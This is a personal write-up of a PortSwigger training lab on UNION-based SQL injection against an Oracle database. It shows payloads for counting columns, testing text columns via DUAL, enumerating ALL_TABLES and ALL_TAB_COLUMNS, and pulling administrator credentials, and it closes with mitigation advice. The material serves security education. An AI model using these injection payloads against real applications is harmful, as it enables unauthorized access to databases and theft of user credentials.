# Lab 02: SQL Injection – Listing Database Contents on Oracle

> [!info] Lab details
> - **Platform:** PortSwigger Web Security Academy
> - **Difficulty:** Practitioner
> - **Category:** SQL injection
> - **Technique:** UNION-based SQL injection and Oracle data-dictionary enumeration
> - **Date documented:** 2026-12-29
> - **Status:** Solved (as reported)

[Open the official lab](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-oracle)

## Objective

Exploit the vulnerable product category filter in this authorized training lab to determine the original query's column count, identify text-compatible columns, enumerate Oracle database metadata, locate the users table and its credential columns, and use the lab credentials to complete the exercise.

> **Safety note:** This write-up documents an intentionally vulnerable PortSwigger training lab. The extracted password is deliberately omitted. Do not publish lab credentials, session cookies, or credentials belonging to real users.

## Environment and injection point

- **Platform:** PortSwigger Web Security Academy
- **Tooling:** Burp Suite Repeater
- **Vulnerable parameter:** `category`
- **Example request:** `GET /filter?category=Accessories HTTP/2`

SQL injection occurs when untrusted input is incorporated into an SQL statement in a way that allows the input to alter the query's structure or behavior.

## Methodology and findings

### 1. Determine the number of columns

I used controlled `ORDER BY` tests against the category parameter:

```sql
Accessories' ORDER BY 1--
Accessories' ORDER BY 2--
Accessories' ORDER BY 3--
```

**Observed results:**

- `ORDER BY 1`: worked.
- `ORDER BY 2`: worked.
- `ORDER BY 3`: produced an error.

**Conclusion:** The original query returns two columns. An invalid column position can cause an error, so the highest successful position helps establish the result-column count.

### 2. Identify columns that accept text

Oracle requires a `FROM` clause for a SELECT statement. The special one-row `DUAL` table is commonly used when selecting literal expressions.

I tested each output position independently:

```sql
' UNION SELECT 'abc', NULL FROM DUAL--
' UNION SELECT NULL, 'abc' FROM DUAL--
```

**Observed result:** Both tests worked.

**Conclusion:** Both columns can accept text-compatible values. Using `NULL` in the other position isolates the column being tested while preserving the two-column UNION structure.

### 3. Understand Oracle metadata views

Oracle provides data-dictionary views that describe database objects:

| View | What it describes |
|---|---|
| `USER_TABLES` | Tables owned by the current user |
| `ALL_TABLES` | Tables accessible to the current user |
| `ALL_TAB_COLUMNS` | Columns of tables accessible to the current user |

The distinction matters: a table can be accessible to a database user without being owned by that user.

### 4. Enumerate table names

I queried Oracle's `ALL_TABLES` view:

```sql
SELECT TABLE_NAME, NULL
FROM ALL_TABLES;
```

**Tables noticed during enumeration:**

- `APP_USERS_AND_ROLES`
- `USERS_PXAIYY`

I initially investigated `APP_USERS_AND_ROLES`, but it was not the target table needed for this lab. The relevant table discovered later was:

**Target table:** `USERS_PXAIYY`

### 5. Enumerate columns in the target table

Oracle's `ALL_TAB_COLUMNS` view provides column metadata. I used:

```sql
SELECT COLUMN_NAME, NULL
FROM ALL_TAB_COLUMNS
WHERE TABLE_NAME = 'USERS_PXAIYY';
```

**Discovered columns:**

| Column | Purpose inferred from its name |
|---|---|
| `USERNAME_UAEGDV` | Username |
| `PASSWORD_JONSZO` | Password |

I made several spelling errors while exploring this view, including misspelling `COLUMN_NAME` and replacing underscores with hyphens in the dictionary-view name. The correct view name is `ALL_TAB_COLUMNS`.

### 6. Investigate an incorrect table

I also inspected `APP_USERS_AND_ROLES` and found these columns:

- `GUID` — reported data type: `RAW`
- `ISROLE` — reported data type: `VARCHAR2`
- `NAME` — reported data type: `VARCHAR2`

An attempt to retrieve data from this table resulted in an HTTP 500 response.

**Lesson:** Discovering a table and its columns does not prove it is the table relevant to the lab objective. An HTTP 500 response indicates a server-side failure, but does not by itself reveal whether the cause was SQL syntax, a data-type issue, or application behavior.

### 7. Retrieve the lab credentials

After identifying the correct table and columns, I used this SELECT structure:

```sql
SELECT USERNAME_UAEGDV, PASSWORD_JONSZO
FROM USERS_PXAIYY;
```

The corresponding UNION query uses two selected expressions to match the original query's two-column result.

**Observed username:** `administrator`

**Password:** Redacted. The lab password is intentionally not included in this public write-up.

### 8. Complete the lab

The administrator credentials were used for the lab's login objective. The lab was reported as solved.

No password, authentication cookie, or other secret is stored in this repository.

## Consolidated findings

| Item | Finding |
|---|---|
| Injection point | `category` parameter |
| Original query columns | 2 |
| Text-compatible columns | Both |
| Oracle helper table | `DUAL` |
| Metadata views | `ALL_TABLES`, `ALL_TAB_COLUMNS` |
| Relevant users table | `USERS_PXAIYY` |
| Username column | `USERNAME_UAEGDV` |
| Password column | `PASSWORD_JONSZO` |
| Retrieved username | `administrator` |
| Password | Redacted |
| Lab status | Solved (as reported) |

## Mistakes and troubleshooting notes

| Mistake or observation | Correction / lesson |
|---|---|
| Investigated `APP_USERS_AND_ROLES` first | Continued enumeration and identified `USERS_PXAIYY` as the relevant table |
| Misspelled `COLUMN_NAME` | Use the exact identifier spelling |
| Used hyphens instead of underscores | Oracle dictionary-view names use underscores |
| Misspelled `ALL_TAB_COLUMNS` | Verify metadata view names carefully |
| Received HTTP 500 while querying the other table | Treat it as a server-side error; investigate the actual query and response rather than assuming one cause |
| Initially misunderstood `NULL` | Use `NULL` as a placeholder to test one UNION output column at a time |

## Key concepts learned

- **UNION-based SQL injection:** Combines the original query's results with a second SELECT statement. The SELECT statements must return the same number of columns, with compatible data types in corresponding positions.
- **`ORDER BY`:** Can help infer the number of selected columns by testing column positions.
- **`DUAL`:** Oracle's one-row table, often used to select literal values or expressions.
- **`ALL_TABLES`:** Lists tables accessible to the current database user.
- **`USER_TABLES`:** Lists tables owned by the current database user.
- **`ALL_TAB_COLUMNS`:** Describes columns in accessible tables.
- **`NULL`:** Represents an unknown or missing value and can serve as a compatible placeholder in a UNION test.
- **HTTP 500:** A generic server-side error; it is not a diagnosis of the underlying SQL problem.

## Mitigation and secure development

- Use parameterized queries / prepared statements so user input is treated as data rather than executable SQL.
- Avoid building SQL statements by concatenating untrusted input.
- Apply allowlist validation where appropriate, especially for values such as sort keys that cannot always be bound as ordinary parameters.
- Give application database accounts only the privileges they require.
- Avoid exposing database errors, schema details, or sensitive query results to end users.
- Log and monitor suspicious input and unexpected database errors.

## Completion checklist

- [x] Identify the vulnerable category parameter
- [x] Determine that the original query has two columns
- [x] Confirm both columns accept text-compatible values
- [x] Use Oracle's `DUAL` table in UNION tests
- [x] Enumerate accessible table names
- [x] Identify the relevant users table
- [x] Enumerate username and password columns
- [x] Retrieve the administrator username and lab password
- [x] Complete the lab (reported solved)

## Personal takeaway

This lab helped me understand how database-specific syntax changes an SQL injection workflow. Unlike the non-Oracle exercise, this lab used Oracle's `DUAL` table and data-dictionary views such as `ALL_TABLES` and `ALL_TAB_COLUMNS`. I also learned to verify the target table instead of assuming the first interesting-looking table is the correct one, and to treat an HTTP 500 response as a symptom that needs investigation rather than a definitive explanation.

## Further study

- UNION-based SQL injection
- Error-based SQL injection
- Blind SQL injection
- Oracle database enumeration and data-dictionary views
- Burp Suite Repeater request/response analysis
- Parameterized queries and prepared statements
- Database-specific SQL syntax
